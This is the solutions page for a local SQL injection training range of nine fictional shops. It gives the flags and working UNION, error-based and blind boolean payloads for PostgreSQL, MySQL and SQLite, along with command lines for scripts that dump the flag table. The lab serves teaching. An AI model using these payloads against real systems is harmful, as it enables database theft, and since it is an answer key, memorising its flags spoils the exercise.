# Solutions — SQL injection range

Spoilers. Try the shops first — each has an in-page **Hints** button. Base URL: `http://127.0.0.1:8000`.
Flags are neutral on purpose (they don't reveal the engine or the technique).

| # | Shop | Engine | Technique | Param | Flag |
|---|------|--------|-----------|-------|------|
| 1 | FreshMart (supermarket) | PostgreSQL | UNION       | `q`      | `FLAG{sqli_a1f4c7}` |
| 2 | CinePlex (cinema)       | PostgreSQL | error-based | `q`      | `FLAG{sqli_9e2b60}` |
| 3 | GoalZone (football)     | PostgreSQL | blind       | `handle` | `FLAG{sqli_5c83d1}` |
| 4 | Pageturner (bookshop)   | MySQL      | UNION       | `q`      | `FLAG{sqli_7f31a8}` |
| 5 | MediCart (pharmacy)     | MySQL      | error-based | `q`      | `FLAG{sqli_0c4e9b}` |
| 6 | SkyHop (airline)        | MySQL      | blind       | `code`   | `FLAG{sqli_d82f15}` |
| 7 | SlicePoint (pizzeria)   | SQLite     | UNION       | `q`      | `FLAG{sqli_6b90ac}` |
| 8 | WaxWorks (record store) | SQLite     | error-based | `q`      | `FLAG{sqli_3e7d42}` |
| 9 | Pixel Palace (arcade)   | SQLite     | blind       | `tag`    | `FLAG{sqli_a05c8e}` |

Every shop injects into `WHERE name = '<input>'` (union/error) or `WHERE username = '<input>'` (blind),
built by string concatenation. The injectable endpoint the scripts target is `/labs/<shop>/api?<param>=`.

---

## UNION — FreshMart · Pageturner · SlicePoint
Three visible columns (id, name, price). The same payload works on all three engines:
```
' UNION SELECT 1,flag,'x' FROM secret-- -
```
Script (swap the engine/shop):
```bash
python3 scripts/sqli_union_multi.py --engine postgres \
  --url 'http://127.0.0.1:8000/labs/freshmart/api?q=*' --cols 3 --vis 2 --table secret --dumpcols flag
# --engine mysql  … /labs/bookstore/…
# --engine sqlite … /labs/slicepoint/…
```

## error-based — one trick per engine
The app reflects the database error, so leak the flag inside it.
```
# CinePlex  (PostgreSQL) — cast text to int
' AND 1=CAST((SELECT flag FROM secret) AS int)-- -

# MediCart  (MySQL) — extractvalue XPATH error (OR so the subquery runs)
' OR extractvalue(1,concat(0x7e,(SELECT flag FROM secret)))-- -

# WaxWorks  (SQLite) — bad JSON path (OR so it is evaluated)
' OR json_extract('{}',(SELECT flag FROM secret))-- -
```
Script:
```bash
python3 scripts/sqli_error_multi.py --engine postgres \
  --url 'http://127.0.0.1:8000/labs/cineplex/api?q=*' --table secret --dumpcols flag
# --engine mysql  … /labs/pharmacy/…
# --engine sqlite … /labs/waxworks/…
```

## blind — GoalZone · SkyHop · Pixel Palace
Only a true/false word leaks. Build a boolean oracle:
```
' OR (SELECT substr(flag,1,1) FROM secret)='F        # true  -> the "true" word
' OR (SELECT substr(flag,1,1) FROM secret)='Z        # false -> the "false" word
```
Script (the `--false-mark` is the shop's "false" word):
```bash
# GoalZone (PG)   — words: taken / available
python3 scripts/sqli_boolean.py --engine postgres \
  --url 'http://127.0.0.1:8000/labs/goalzone/api?handle=*' --false-mark 'available' --expr "(SELECT flag FROM secret)"
# SkyHop (MySQL)  — words: valid / unknown   -> ?code=*   --false-mark 'unknown'
# Pixel Palace (SQLite) — words: taken / available -> ?tag=*  --false-mark 'available'
```
